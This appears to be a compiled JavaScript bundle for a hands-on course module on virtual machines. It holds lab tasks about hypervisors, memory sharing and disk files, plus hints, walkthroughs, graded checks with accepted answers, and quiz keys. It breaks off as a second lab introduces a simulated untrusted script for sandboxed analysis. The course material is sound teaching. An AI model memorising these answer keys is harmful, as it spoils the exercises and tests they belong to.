import"./chunk.JYSITELL.js";var o={id:"07-virtualisation",number:7,title:"Virtualisation and cloud",tagline:"Computers inside computers, containers, and machines that you rent by the hour.",skills:["Virtual machines","Snapshots","Virtual networks","Containers","Images and Dockerfiles","Compose","Container security","Cloud servers","Storage","Access policies","Cloud mistakes"],summary:"Hardly any program runs alone on its own computer today. You build virtual machines and safe test labs, pack programs into containers, run them together, rent servers in a cloud, and learn to see and repair the mistakes that attackers look for.",qc:[19,18,18,14,9,9,5],rabbits:[{id:"turtles",title:"A machine in a machine in a machine",story:"Can a virtual machine run a virtual machine? Yes, it is called nested virtualisation, and people have stacked four and five levels only to see it. Each level is slower. You are now a simulated computer in a browser, which is likely in a container of its own.",clue:"Ask any computer of this module for `inception`.",when:"tried(/^inception\\b/i)",link:["How KVM runs guests in guests","https://docs.kernel.org/virt/kvm/x86/running-nested-guests.html"],clueHtml:"Ask any computer of this module for <code>inception</code>."}],labs:[{schema_version:1,id:"01-virtual-machines",title:"A computer inside a computer",summary:"Look at a virtual machine from both sides, find out what a hypervisor does, and build a machine of your own.",track:"core",difficulty:"beginner",estimated_minutes:40,tags:["virtual machine","hypervisor","kvm","resources"],objectives:["Say what a hypervisor does and tell the two types apart","See a virtual machine from the host and from the guest","Build a machine and install a system","Share memory and disk between machines"],standards:{nist:["SP 800-125","SP 800-125A Rev. 1"],cis:["Control 1"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["vmm"],world:{host:"bench01",ip:"10.20.4.90"},apps:["slipway","vmwin","terminal","files","guide"],open:["slipway","terminal"],banner:!1,notify:{title:"Your new workbench",body:"From ops: bench01 is yours now. It has a lot of memory, and Slipway is installed. Martin left two machines on it. Please look at them, then build one for the tide board.",icon:"slipway"},files:[{path:"/home/learner/estate.csv",age:9,content:`computer,what is installed on the hardware,what runs on top
hv01,a hypervisor and nothing else,14 virtual machines
hv02,a hypervisor and nothing else,9 virtual machines
laptop-mary,Windows 11,"a mail program, a browser, and an app that runs one Linux machine"
files01,Ubuntu Server,file shares
`}],vmm:{hw:{threads:8,mem:16384,own:3072,disk:200},machines:[{name:"web-test",os:"ubuntu",cpu:2,mem:2048,disk:20,mode:"nat",state:"running",web:`<h1>Test page</h1>
`,note:"Martin tests the new web page here"},{name:"berth-old",os:"ubuntu",cpu:4,mem:12288,disk:60,mode:"nat",note:"The old berth planner. Do not delete",grown:9.5}]}},checks:[{id:"cpu",title:"`lscpu` in the terminal describes the processor of bench01. What does it call the hardware help for virtual machines?",detail:"Look at the line `Virtualization`.",type:"answer_submitted",prompt:"A short name",accept:["VT-x","vtx","vt x"],see:{t:"Help from the processor",id:"s-help-from-the-processor"},near:[{k:"ans",v:"kvm",html:"KVM is the part of the Linux kernel that uses it. What does the processor call it?"},{k:"ans",v:"amd-v",html:"That is the name on AMD processors. What does this one say?"}],hints:["Type <code>lscpu</code> in the terminal, and read the last lines.","You look for the line that begins with <code>Virtualization:</code>.","It is <strong>VT-x</strong>. On a computer with an AMD processor it would say AMD-V."],learnHtml:"Guests need help from the processor, or they are far too slow. Intel and AMD have built special instructions for it. <code>lscpu</code> prints everything that Linux knows about the processor, and also the name of this technology.",answer:{v:"VT-x"},titleHtml:"<code>lscpu</code> in the terminal describes the processor of bench01. What does it call the hardware help for virtual machines?",detailHtml:"Look at the line <code>Virtualization</code>."},{id:"type2",title:"`~/estate.csv` lists four computers. Which one has a type 2 hypervisor?",type:"answer_submitted",prompt:"Name of the computer",accept:["laptop-mary"],see:{t:"Two types of hypervisor",id:"s-two-types-of-hypervisor"},near:[{k:"ans",v:"hv01",html:"There, the hypervisor sits directly on the hardware. That is type 1."},{k:"ans",v:"hv02",html:"There, the hypervisor sits directly on the hardware. That is type 1."},{k:"ans",v:"files01",html:"This one has only file shares, and no hypervisor."}],hints:["Read the file: <code>cat estate.csv</code>. One computer in the list has no hypervisor at all.","hv01 and hv02 have only a hypervisor on the hardware. That is type 1. Who runs a virtual machine in an app?","It is <strong>laptop-mary</strong>: first Windows 11, and then an app that runs one Linux machine."],learnHtml:"The question is always the same: what was installed on the hardware first? If the hypervisor is the first thing, it is type 1. If there is a normal desktop system, and the hypervisor is an app on it, it is type 2.",answer:{v:"laptop-mary"},titleHtml:"<code>~/estate.csv</code> lists four computers. Which one has a type 2 hypervisor?"},{id:"mem",title:"`web-test` is running. How many MB of memory did it get?",detail:"Slipway shows it under Details, System. In the terminal: `slipway showvminfo web-test`.",type:"answer_submitted",prompt:"MB",accept:["2048","2048 mb","2048mb","2 gb","2gb"],see:{t:"Two views of the same machine",id:"s-two-views-of-the-same-machine"},near:[{k:"ans",v:"12288",html:"That is berth-old, the other machine."}],hints:["Click web-test in the list on the left.","Look at Details, block System, line Base Memory.","It is <strong>2048</strong> MB. In the terminal, <code>slipway showvminfo web-test</code> prints it as Memory size."],learnHtml:"Slipway is the manager for the machines on bench01. The window and the command <code>slipway</code> show the same things, so use what you like better. The memory of a machine is taken from the memory of the host.",answer:{v:"2048"},titleHtml:"<code>web-test</code> is running. How many MB of memory did it get?",detailHtml:"Slipway shows it under Details, System. In the terminal: <code>slipway showvminfo web-test</code>."},{id:"left",title:"How many MB of memory has bench01 left for more machines?",detail:"`slipway list hostinfo` prints it as Memory available.",type:"answer_submitted",prompt:"MB",accept:["11264","11264 mb","11 gb","11gb"],see:{t:"Sharing the host",id:"s-sharing-the-host"},near:[{k:"ans",v:"16384",html:"That is all the memory of the computer. Part of it is in use."},{k:"ans",v:"5120",html:"That is what is in use. How much is free?"}],hints:["<code>slipway list hostinfo</code> describes bench01. In the window, look below the list of machines.","You look for the line Memory available.","16384 in total, 3072 for bench01 itself, 2048 for web-test. <strong>11264</strong> MB are left."],learnHtml:"Memory is set aside when a machine starts. So before you start one more, look at what is left. The host needs some for itself too.",answer:{v:"11264"},titleHtml:"How many MB of memory has bench01 left for more machines?",detailHtml:"<code>slipway list hostinfo</code> prints it as Memory available."},{id:"inside",title:"Go inside. On the screen of `web-test`, run `systemd-detect-virt`",detail:"Select web-test in Slipway, and press Show.",type:"simulated_state",condition:"detect-virt == web-test",see:{t:"Two views of the same machine",id:"s-two-views-of-the-same-machine"},near:[{k:"if",cond:"detect-virt == host",html:"You asked bench01, and it said none: it is a real computer. Now ask in the window of web-test."}],hints:["In Slipway, select web-test and press Show. It looks like a terminal, because it is the screen of a server without a desktop.","Click into the black area, type <code>systemd-detect-virt</code>, and press Enter.","The prompt must say <code>learner@web-test</code>. There, run <code>systemd-detect-virt</code>. It prints kvm."],learnHtml:"Each machine has a window with its screen. What you type there happens inside. The command <code>systemd-detect-virt</code> asks: am I real? It looks at the names of the devices, the same way some malware does.",answer:{cmds:["slipway startvm web-test --type separate","[vmwin] systemd-detect-virt"]},titleHtml:"Go inside. On the screen of <code>web-test</code>, run <code>systemd-detect-virt</code>",detailHtml:"Select web-test in Slipway, and press Show."},{id:"threads",title:"Still inside: how many processors does `web-test` believe it has?",type:"answer_submitted",prompt:"Number",accept:["2"],see:{t:"Two views of the same machine",id:"s-two-views-of-the-same-machine"},near:[{k:"ans",v:"8",html:"That is bench01. Ask inside web-test."}],hints:["The command is short: number of processors.","<code>nproc</code> in the window of web-test.","It prints <strong>2</strong>. On bench01, the same command prints 8."],learnHtml:"The guest knows nothing about the eight threads of the host. It sees only what it was given.",answer:{v:"2"},titleHtml:"Still inside: how many processors does <code>web-test</code> believe it has?"},{id:"file",title:"Back on bench01: for the host, the whole disk of `web-test` is one file. What is it called?",detail:"Look into `~/VMs/web-test`.",type:"answer_submitted",prompt:"File name",accept:["web-test.qcow2","~/vms/web-test/web-test.qcow2","/home/learner/VMs/web-test/web-test.qcow2"],see:{t:"Two views of the same machine",id:"s-two-views-of-the-same-machine"},near:[{k:"ans",v:"web-test.xml",html:"That one is a small text file with the settings. The disk is the other one."}],hints:["List the folder: <code>ls ~/VMs/web-test</code>.","The .xml file holds the settings. The other one is the disk.","It is <strong>web-test.qcow2</strong>."],learnHtml:"Now go back to the terminal of bench01. For the host, a virtual machine is only a folder with some files: the settings, and the disk. Whoever can copy these files has the whole computer, with all its passwords. So protect them.",answer:{v:"web-test.qcow2"},titleHtml:"Back on bench01: for the host, the whole disk of <code>web-test</code> is one file. What is it called?",detailHtml:"Look into <code>~/VMs/web-test</code>."},{id:"thin",title:"The guest sees a disk of 20 GB. Show how much space it really takes on bench01",type:"simulated_state",condition:"qemu-img == web-test || typed(/^(sudo )?(ls -\\w*l\\w*|du\\b).*(VMs\\/web-test|qcow2)/)",see:{t:"Sharing the host",id:"s-sharing-the-host"},near:[{k:"prog",name:"qemu-img"}],hints:["Ask for the size of the file. You know commands for that from Linux 101.","<code>ls -lh</code> or <code>du -h</code> with the path of the file. <code>qemu-img info</code> shows both sizes.","<code>qemu-img info ~/VMs/web-test/web-test.qcow2</code>. The virtual size is 20 GiB, the disk size is much less."],learnHtml:"This disk is dynamically allocated: it grows. The guest sees 20 GB, but the file holds only what was written so far. That saves space. It is also a promise that the host may not be able to keep, if all guests fill their disks.",answer:{cmds:["qemu-img info ~/VMs/web-test/web-test.qcow2"]},titleHtml:"The guest sees a disk of 20 GB. Show how much space it really takes on bench01"},{id:"full",title:"Start `berth-old`. It fails. Read why, give it 4096 MB, and start it",detail:"Settings, System, Motherboard, Base Memory.",type:"simulated_state",condition:"vm-nomem == berth-old && vmis(berth-old, mem, 4096) && vmup(berth-old)",see:{t:"Sharing the host",id:"s-sharing-the-host"},near:[{k:"if",cond:"vmis(berth-old, mem, 4096) && !vm-nomem",html:"Good. But start it once with its old memory first, to see the message. Or is it running already?"},{k:"if",cond:"vm-nomem == berth-old && !vmis(berth-old, mem, 4096)",html:"You saw the message. Now open Settings, System, and give it 4096 MB. Press OK."},{k:"if",cond:"vm-nomem == berth-old && vmis(berth-old, mem, 4096)",html:"The memory is right. Now start it."}],hints:["Click berth-old, then Start. Read the message.","Press Settings, choose the page System, and write 4096 as Base Memory. Press OK, then Start.","In the terminal it is: <code>slipway startvm berth-old</code>, <code>slipway modifyvm berth-old --memory 4096</code>, and again <code>slipway startvm berth-old</code>."],learnHtml:"berth-old was built on a larger computer. When you start it, Slipway tries to set aside 12288 MB, and there is not enough. Machines can get more or less memory, but only while they are off.",answer:{cmds:["slipway startvm berth-old","slipway modifyvm berth-old --memory 4096","slipway startvm berth-old"]},titleHtml:"Start <code>berth-old</code>. It fails. Read why, give it 4096 MB, and start it",detailHtml:"Settings, System, Motherboard, Base Memory."},{id:"make",title:"Make a machine `tide-board`: Ubuntu disc, 2 processors, 2048 MB of memory, a disk of 10 GB that grows",detail:"Slipway, New. Do not pre-allocate the disk.",type:"simulated_state",condition:"vmis(tide-board, cpu, 2) && vmis(tide-board, mem, 2048) && vmis(tide-board, disk.size, 10) && vmis(tide-board, disk.kind, thin) && (vmLike(tide-board, iso, /ubuntu/) || vmis(tide-board, os, ubuntu))",see:{t:"The life of a machine",id:"s-the-life-of-a-machine"},near:[{k:"if",cond:"vm(tide-board) && vmis(tide-board, disk.kind, thick)",html:"This disk took all its space at once. Remove the machine, and leave Pre-allocate Full Size empty this time."},{k:"if",cond:"vm(tide-board) && !vmLike(tide-board, iso, /ubuntu/) && !vmis(tide-board, os, ubuntu)",html:"The drive is empty or has another disc in it. Choose the Ubuntu ISO in Settings, Storage."},{k:"if",cond:"vm(tide-board)",html:"The machine is there. Compare the numbers under Details: 2 processors, 2048 MB, 10 GB. You can change them in Settings, but a disk only grows."}],hints:["The button New is in the toolbar.","Name: tide-board. ISO Image: ubuntu-24.04-server.iso. You can type the numbers next to the sliders. Leave Pre-allocate Full Size empty.","tide-board, ubuntu-24.04-server.iso, Base Memory 2048, Processors 2, disk 10 GB, <strong>Finish</strong>. The answer below does the same with commands."],learnHtml:"Now you choose the hardware. A new machine is empty, like a computer fresh from the box. So it also needs a disc in the drive, from which the system can be installed.",answer:{cmds:["slipway createvm --name tide-board --ostype Ubuntu_64 --register","slipway modifyvm tide-board --memory 2048 --cpus 2 --nic1 nat","slipway createmedium disk --filename ~/VMs/tide-board/tide-board.qcow2 --size 10240","slipway storageattach tide-board --storagectl SATA --port 1 --type dvddrive --medium ~/ISOs/ubuntu-24.04-server.iso"]},titleHtml:"Make a machine <code>tide-board</code>: Ubuntu disc, 2 processors, 2048 MB of memory, a disk of 10 GB that grows",detailHtml:"Slipway, New. Do not pre-allocate the disk."},{id:"install",title:"Start `tide-board` and install Ubuntu on it",detail:"The installer appears in the window of the machine. Reboot at the end.",type:"simulated_state",condition:"vmis(tide-board, os, ubuntu) && vmup(tide-board)",see:{t:"The life of a machine",id:"s-the-life-of-a-machine"},near:[{k:"if",cond:"vmstate(tide-board, off) && !vmis(tide-board, os, ubuntu)",html:"It is off. Press Start, and the installer appears in its window."},{k:"if",cond:"vmis(tide-board, os, ubuntu)",html:"Ubuntu is on the disk. Now remove the medium and reboot, with the button in the window."}],hints:["Select tide-board, and press Start. Its window opens.","The name of the server is fine as it is. Press Install, and wait for the end.","Start. In the window press Install. When it is finished, press Remove the medium and reboot now, and wait until the prompt appears."],learnHtml:"The machine starts, finds an empty disk, and boots from the disc. The installer writes the system to the virtual disk. The disk of bench01 is safe. After that you take the disc out, or it would start the installer again.",answer:{steps:["Start.","In the window press Install.","When it is finished, press Remove the medium and reboot now, and wait until the prompt appears."]},titleHtml:"Start <code>tide-board</code> and install Ubuntu on it",detailHtml:"The installer appears in the window of the machine. Reboot at the end."},{id:"chassis",title:"Run `hostnamectl` inside `tide-board`. Which chassis does it report?",type:"answer_submitted",prompt:"One word",accept:["vm","virtual machine"],see:{t:"Two views of the same machine",id:"s-two-views-of-the-same-machine"},near:[{k:"ans",v:"kvm",html:"That is the line Virtualization, the technology. The chassis is one line higher."},{k:"ans",v:"server",html:"That may be true for bench01. What does the guest say?"}],hints:["Type it in the window of tide-board, not in the terminal of bench01.","Look at the line Chassis.","It says <strong>vm</strong>, for virtual machine."],learnHtml:"A chassis is the case of a computer: desktop, laptop, server. Your new machine has none. <code>hostnamectl</code> shows what the system believes about itself.",answer:{v:"vm"},titleHtml:"Run <code>hostnamectl</code> inside <code>tide-board</code>. Which chassis does it report?"},{id:"clean",title:"Shut `tide-board` down properly. Do not cut its power",type:"simulated_state",condition:"vmstate(tide-board, off) && vmis(tide-board, clean, true) && vmis(tide-board, os, ubuntu)",see:{t:"The life of a machine",id:"s-the-life-of-a-machine"},near:[{k:"if",cond:"vm-poweroff == tide-board && vmstate(tide-board, off)",html:"You cut the power. Start it again, watch how it repairs its disk, and then use ACPI Shutdown."}],hints:["The button Stop has three choices. Only one of them asks the guest politely.","In the window it is Machine, ACPI Shutdown. Inside the guest, <code>sudo poweroff</code> does the same.","Press Stop, then <strong>ACPI Shutdown</strong>. Or: <code>slipway controlvm tide-board acpipowerbutton</code>"],learnHtml:"A clean shutdown gives programs time to save their work. Power Off is like pulling the plug, and is only for machines that no longer answer. ACPI is the standard behind the power button.",answer:{cmds:["slipway controlvm tide-board acpipowerbutton"]},titleHtml:"Shut <code>tide-board</code> down properly. Do not cut its power"}],flags:[],quiz:[{id:"q1",prompt:"What does a hypervisor do?",options:["It shares one real computer between several virtual ones","It searches a computer for viruses","It copies all files of a computer to another one over the network","It makes one processor run faster by using several disks at once"],correct:0,explanation:"Each guest gets a part of the processor time, the memory and the disk, and believes that it is alone.",promptHtml:"What does a hypervisor do?",optionsHtml:["It shares one real computer between several virtual ones","It searches a computer for viruses","It copies all files of a computer to another one over the network","It makes one processor run faster by using several disks at once"],explHtml:"Each guest gets a part of the processor time, the memory and the disk, and believes that it is alone."},{id:"q2",prompt:"Where does a type 1 hypervisor run?",options:["Inside a virtual machine","As a program under Windows or macOS","Directly on the hardware","In the browser"],correct:2,explanation:"Type 1 is the first software on the machine. That is why data centres use it. Type 2 is a program on a normal desktop system.",promptHtml:"Where does a type 1 hypervisor run?",optionsHtml:["Inside a virtual machine","As a program under Windows or macOS","Directly on the hardware","In the browser"],explHtml:"Type 1 is the first software on the machine. That is why data centres use it. Type 2 is a program on a normal desktop system."},{id:"q3",prompt:"A guest has a growing disk of 100 GB, and 8 GB are used. How large is the file on the host?",options:["0 GB","100 GB","It depends on the memory","A little more than 8 GB"],correct:3,explanation:"A growing disk, also called thin, takes only what was written. Watch out: several of them can together promise more than the host has.",promptHtml:"A guest has a growing disk of 100 GB, and 8 GB are used. How large is the file on the host?",optionsHtml:["0 GB","100 GB","It depends on the memory","A little more than 8 GB"],explHtml:"A growing disk, also called thin, takes only what was written. Watch out: several of them can together promise more than the host has."},{id:"q4",prompt:"Three machines with 6 GB each should run on a host with 16 GB. What happens?",options:["All three run, only a little slower","The third one refuses to start, for lack of memory","The host borrows memory from the disk","The hypervisor halves the memory of each one"],correct:1,explanation:"The hypervisor sets memory aside when a machine starts. Processor time is easier to share, because machines take turns. Some hypervisors can promise more memory than there is, and pay for it with speed.",promptHtml:"Three machines with 6 GB each should run on a host with 16 GB. What happens?",optionsHtml:["All three run, only a little slower","The third one refuses to start, for lack of memory","The host borrows memory from the disk","The hypervisor halves the memory of each one"],explHtml:"The hypervisor sets memory aside when a machine starts. Processor time is easier to share, because machines take turns. Some hypervisors can promise more memory than there is, and pay for it with speed."},{id:"q5",prompt:"Why is cutting the power worse than shutting down?",options:["The virtual disk is deleted together with the machine","The guest cannot finish writing its files","The hypervisor has to be installed again","It uses more electricity than a normal shutdown"],correct:1,explanation:"It is like pulling the plug of a real computer. File systems often repair themselves, but databases can lose data.",promptHtml:"Why is cutting the power worse than shutting down?",optionsHtml:["The virtual disk is deleted together with the machine","The guest cannot finish writing its files","The hypervisor has to be installed again","It uses more electricity than a normal shutdown"],explHtml:"It is like pulling the plug of a real computer. File systems often repair themselves, but databases can lose data."}],groups:[{title:"The host",checks:["cpu","type2","mem","left"]},{title:"Inside and outside",checks:["inside","threads","file","thin"]},{title:"A machine that wants too much",checks:["full"]},{title:"Build your own",checks:["make","install","chassis","clean"]}],walk:`<ol>
<li><code>lscpu</code>: Virtualization: VT-x</li>
<li><code>cat ~/estate.csv</code>: laptop-mary has Windows first, and the hypervisor is an app</li>
<li>Details, System: Base Memory 2048 MB</li>
<li><code>slipway list hostinfo</code>: 11264 MByte available</li>
<li>Slipway, web-test, Show. There, <code>systemd-detect-virt</code> prints kvm</li>
<li>In the same window: <code>nproc</code> prints 2</li>
<li><code>ls ~/VMs/web-test</code>: web-test.qcow2</li>
<li><code>qemu-img info ~/VMs/web-test/web-test.qcow2</code> or <code>du -h</code></li>
<li>berth-old wants 12288 MB. Settings, System, Base Memory 4096, OK, Start</li>
<li>New: tide-board, the Ubuntu ISO, 2048 MB, 2 processors, 10 GB</li>
<li>Start, Install, then Remove the medium and reboot now</li>
<li>In its window: <code>hostnamectl</code>, Chassis: vm</li>
<li>Machine, ACPI Shutdown</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a virtual machine is, and what a hypervisor does</li>
<li>The two types of hypervisor</li>
<li>How a machine looks from inside and from outside</li>
<li>How to build one, and how to share out memory, processors and disk</li>
</ul>
<h2 id="s-what-a-virtual-machine-is">What a virtual machine is</h2>
<p>A <strong>virtual machine</strong> (VM) is a computer made of software. It has a processor, memory, a disk and a network card, but none of them is a real part. A program pretends to be the hardware. An operating system installed in it does not notice, or does not care.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Host</strong></td>
<td>The real computer</td>
</tr>
<tr>
<td><strong>Guest</strong></td>
<td>The virtual machine, and the system inside it</td>
</tr>
<tr>
<td><strong>Hypervisor</strong></td>
<td>The software that creates guests and shares the host between them</td>
</tr>
<tr>
<td><strong>Guest Additions</strong> (guest tools, guest agent)</td>
<td>Small helper programs in the guest: shared folders, clipboard, better graphics</td>
</tr>
</tbody></table></div>
<p>Why would you want one?</p>
<ul>
<li><strong>Use the hardware.</strong> Most servers do almost nothing most of the time. Twenty guests can share one good host.</li>
<li><strong>Separate.</strong> Each service has its own system. When one is broken or broken into, the others go on.</li>
<li><strong>Test without fear.</strong> Try an update, an unknown program or an attack in a machine that you can throw away.</li>
<li><strong>Move.</strong> A machine is a few files. You can copy it to another host.</li>
</ul>
<h2 id="s-two-types-of-hypervisor">Two types of hypervisor</h2>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Type 1, &quot;bare metal&quot;</th>
<th>Type 2, &quot;hosted&quot;</th>
</tr>
</thead>
<tbody><tr>
<td>Runs on</td>
<td>The hardware itself</td>
<td>A normal system such as Windows, macOS or Linux</td>
</tr>
<tr>
<td>Feels like</td>
<td>A server that you manage from afar</td>
<td>An app that you open</td>
</tr>
<tr>
<td>Examples</td>
<td>VMware ESXi, Microsoft Hyper-V, Xen</td>
<td>VirtualBox, VMware Workstation</td>
</tr>
<tr>
<td>Used for</td>
<td>Data centres, clouds</td>
<td>Laptops, learning, testing</td>
</tr>
</tbody></table></div>
<p>The border is not always sharp. <strong>KVM</strong> turns the Linux kernel itself into a hypervisor, so Linux with KVM is usually counted as type 1, although a full Linux is there too. Hyper-V slides under Windows when you switch it on. The question that helps: what was installed on the hardware first, and who controls it?</p>
<p>Slipway, the manager in this module, is invented. It is laid out like VirtualBox: a list of machines, Details and Snapshots, a settings window with pages, and a window for each screen (here they are tabs of one window). Its command <code>slipway</code> uses the words of <code>VBoxManage</code>. Underneath it works with KVM. With VMware Workstation or virt-manager you find the same things under similar names. Left out here: graphics, sound, USB, and guests with Windows.</p>
<h2 id="s-help-from-the-processor">Help from the processor</h2>
<p>Modern processors have special instructions for guests. Intel calls them <strong>VT-x</strong>, AMD calls them <strong>AMD-V</strong>. Without them, a guest would be very slow or would not start. They can be switched off in the firmware of the computer, which is the most common reason for the message &quot;KVM is not available&quot;.</p>
<pre><code>lscpu | grep Virtualization        the name of the technology
ls -l /dev/kvm                     exists when Linux can use it
systemd-detect-virt                &quot;none&quot; on real hardware, &quot;kvm&quot; in a KVM guest
</code></pre>
<h2 id="s-two-views-of-the-same-machine">Two views of the same machine</h2>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Inside (guest)</th>
<th>Outside (host)</th>
</tr>
</thead>
<tbody><tr>
<td>Processors</td>
<td><code>nproc</code> shows 2</td>
<td>Two threads that take turns with everything else</td>
</tr>
<tr>
<td>Memory</td>
<td><code>free -h</code> shows about 2 GB</td>
<td>Memory of one program</td>
</tr>
<tr>
<td>Disk</td>
<td><code>/dev/vda</code> with 20 GB</td>
<td>A file, for example <code>web-test.qcow2</code></td>
</tr>
<tr>
<td>Network card</td>
<td><code>enp1s0</code></td>
<td>A virtual cable, see lab 3</td>
</tr>
</tbody></table></div>
<p>The guest does not see the host, and it does not see the other guests. That wall is the reason why virtual machines are used for security. The wall has had holes, though. Flaws that let a program break out of a guest (a <strong>VM escape</strong>) are rare and valuable, and hypervisors need updates like everything else.</p>
<p>Programs can find out that they run in a guest: <code>systemd-detect-virt</code>, <code>hostnamectl</code>, the names of the devices. Some malware checks this, and behaves well when it feels watched.</p>
<h2 id="s-sharing-the-host">Sharing the host</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Resource</th>
<th>How it is shared</th>
<th>When it runs out</th>
</tr>
</thead>
<tbody><tr>
<td>Processor</td>
<td>Guests take turns. You can give out more processors than you have</td>
<td>Everything gets slower</td>
</tr>
<tr>
<td>Memory</td>
<td>Set aside when the guest starts</td>
<td>The next guest does not start</td>
</tr>
<tr>
<td>Disk, <strong>dynamically allocated</strong> (thin)</td>
<td>The file grows with the data</td>
<td>Dangerous: when the host disk is full, all guests stop</td>
</tr>
<tr>
<td>Disk, <strong>pre-allocated</strong>, fixed size (thick)</td>
<td>All space is taken at once</td>
<td>You see it at once</td>
</tr>
</tbody></table></div>
<p>Always leave something for the host. As a start, a small Linux server is happy with 1 or 2 processors and 1 to 2 GB of memory. You can add more later, when the machine is off.</p>
<p>A file format for growing disks is <strong>qcow2</strong> from the QEMU project. It knows two sizes: the one that the guest sees, and the one on your disk.</p>
<pre><code>qemu-img info ~/VMs/web-test/web-test.qcow2
</code></pre>
<h2 id="s-the-life-of-a-machine">The life of a machine</h2>
<ol>
<li><strong>Create</strong> it: name, processors, memory, disk, network.</li>
<li>Put an <strong>installation disc</strong> into the virtual drive. It is an ISO file, a copy of a disc.</li>
<li><strong>Start</strong> it. It finds nothing on the empty disk, so it boots from the disc.</li>
<li><strong>Install</strong> the system, take the disc out, reboot.</li>
</ol>
<div class="md-t"><table>
<thead>
<tr>
<th>Task</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>All machines, or only those that run</td>
<td><code>slipway list vms</code>, <code>slipway list runningvms</code></td>
</tr>
<tr>
<td>One machine</td>
<td><code>slipway showvminfo NAME</code></td>
</tr>
<tr>
<td>Memory of the host</td>
<td><code>slipway list hostinfo</code></td>
</tr>
<tr>
<td>Change settings, while it is off</td>
<td><code>slipway modifyvm NAME --memory 4096 --cpus 2</code></td>
</tr>
<tr>
<td>Start, with a window or without</td>
<td><code>slipway startvm NAME</code>, <code>slipway startvm NAME --type headless</code></td>
</tr>
<tr>
<td>Open the window of a running machine</td>
<td><code>slipway startvm NAME --type separate</code></td>
</tr>
<tr>
<td>Shut down, or power off</td>
<td><code>slipway controlvm NAME acpipowerbutton</code>, <code>slipway controlvm NAME poweroff</code></td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Action</th>
<th>What happens in the guest</th>
</tr>
</thead>
<tbody><tr>
<td>ACPI Shutdown</td>
<td>The guest gets the signal of the power button. Programs save their work and end. The normal way</td>
</tr>
<tr>
<td>Pause</td>
<td>Time stands still. The memory stays in use</td>
</tr>
<tr>
<td>Save State</td>
<td>The memory is written to a file. Later it wakes up where it was</td>
</tr>
<tr>
<td>Power Off</td>
<td>Like pulling the plug. Only when nothing else works</td>
</tr>
</tbody></table></div>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.virtualbox.org/manual/" target="_blank" rel="noopener noreferrer">The manual of VirtualBox</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/125/final" target="_blank" rel="noopener noreferrer">NIST SP 800-125, Guide to Security for Full Virtualization Technologies</a></li>
<li><a href="https://docs.kernel.org/virt/kvm/index.html" target="_blank" rel="noopener noreferrer">The KVM documentation in the Linux kernel</a></li>
<li><a href="https://www.qemu.org/docs/master/system/images.html" target="_blank" rel="noopener noreferrer">QEMU disk images</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"cp40",title:"Older than the moon landing",story:"Virtual machines are not new. In 1967, a small IBM team in Cambridge, Massachusetts ran CP-40, a system that gave each of 14 users an own virtual mainframe. Its descendant, z/VM, still runs in banks today.",clue:"Ask bench01 itself, not a guest, whether it is a virtual machine.",when:"detect-virt == host",link:["The story of CP-40","https://en.wikipedia.org/wiki/IBM_CP-40"],clueHtml:"Ask bench01 itself, not a guest, whether it is a virtual machine."},{id:"bluepill",title:"You take the blue pill",story:"In 2006, Joanna Rutkowska showed Blue Pill: malware that slips a hypervisor under a running Windows, so that the whole system goes on, inside a virtual machine, and never notices. The name comes from The Matrix, of course.",clue:"In any terminal, take the pill that shows you the truth: `red pill`.",when:"tried(/^(take +)?(the +)?(red|blue)[ -]?pill\\b/i)",link:["Blue Pill","https://en.wikipedia.org/wiki/Blue_Pill_(software)"],clueHtml:"In any terminal, take the pill that shows you the truth: <code>red pill</code>."},{id:"jslinux",title:"A PC in a web page",story:"In 2011, Fabrice Bellard wrote a complete PC in JavaScript and started Linux in a browser tab. He is also the author of QEMU, the program behind many virtual machines, and of FFmpeg, and he once held the record for the digits of pi.",clue:"Put the rescue disc into the optical drive of any machine.",when:"vmLike(web-test, iso, /rescue/) || vmLike(berth-old, iso, /rescue/) || vmLike(tide-board, iso, /rescue/)",link:["Start Linux in your browser","https://bellard.org/jslinux/"],clueHtml:"Put the rescue disc into the optical drive of any machine."}]},{schema_version:1,id:"02-snapshots",title:"Snapshots and a safe test lab",summary:"Go back in time, copy whole machines, close every bridge to your own computer, and only then start a program that nobody trusts.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["snapshots","clones","templates","test lab","malware analysis"],objectives:["Take a snapshot and return to it","Say why a snapshot is no backup","Close the bridges between guest and host","Watch what an unknown program does","Clone a machine and give the copy its own identity"],standards:{mitre_attack:["T1497","T1546.004","T1486"],nist:["SP 800-125","SP 800-83 Rev. 1"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["vmm"],world:{host:"bench01",ip:"10.20.4.90"},apps:["slipway","vmwin","terminal","files","guide"],open:["terminal","slipway"],banner:!1,notify:{title:"Is this file safe?",body:"From Paige: a customer sent us a program called Tide Viewer. Nobody dares to start it. Can you find out what it does, without risking your own computer? There is a copy in testbox.",icon:"report"},files:[{path:"/home/learner/share",dir:!0},{path:"/home/learner/share/berth-plan.csv",age:4,content:`berth,ship,day
2,Nordlys,2026-11-19
4,Aurora,2026-11-18
`},{path:"/home/learner/share/salaries-draft.txt",age:2,content:`Draft. Not for everybody.
`}],vmm:{hw:{threads:8,mem:16384,own:3072,disk:200},machines:[{name:"testbox",os:"ubuntu",cpu:2,mem:2048,disk:20,mode:"nat",state:"running",share:"/home/learner/share",clip:"both",note:"For trying things out",files:[{path:"/home/learner/Documents/contract.txt",content:`Contract with the harbour office, 2026
`},{path:"/home/learner/Documents/budget.csv",content:`quarter,amount
Q1,41000
Q2,39500
`},{path:"/home/learner/Documents/photo-list.txt",content:`aurora.jpg
nordlys.jpg
`},{path:"/home/learner/Downloads/tide-viewer.sh",mode:"755",age:1,content:`#!/bin/bash
# Training sample for Shell School. It renames files and does nothing worse.
echo "Tide Viewer 1.0"
echo "High water today at 14:20, berth 4."

# what the customer does not see:
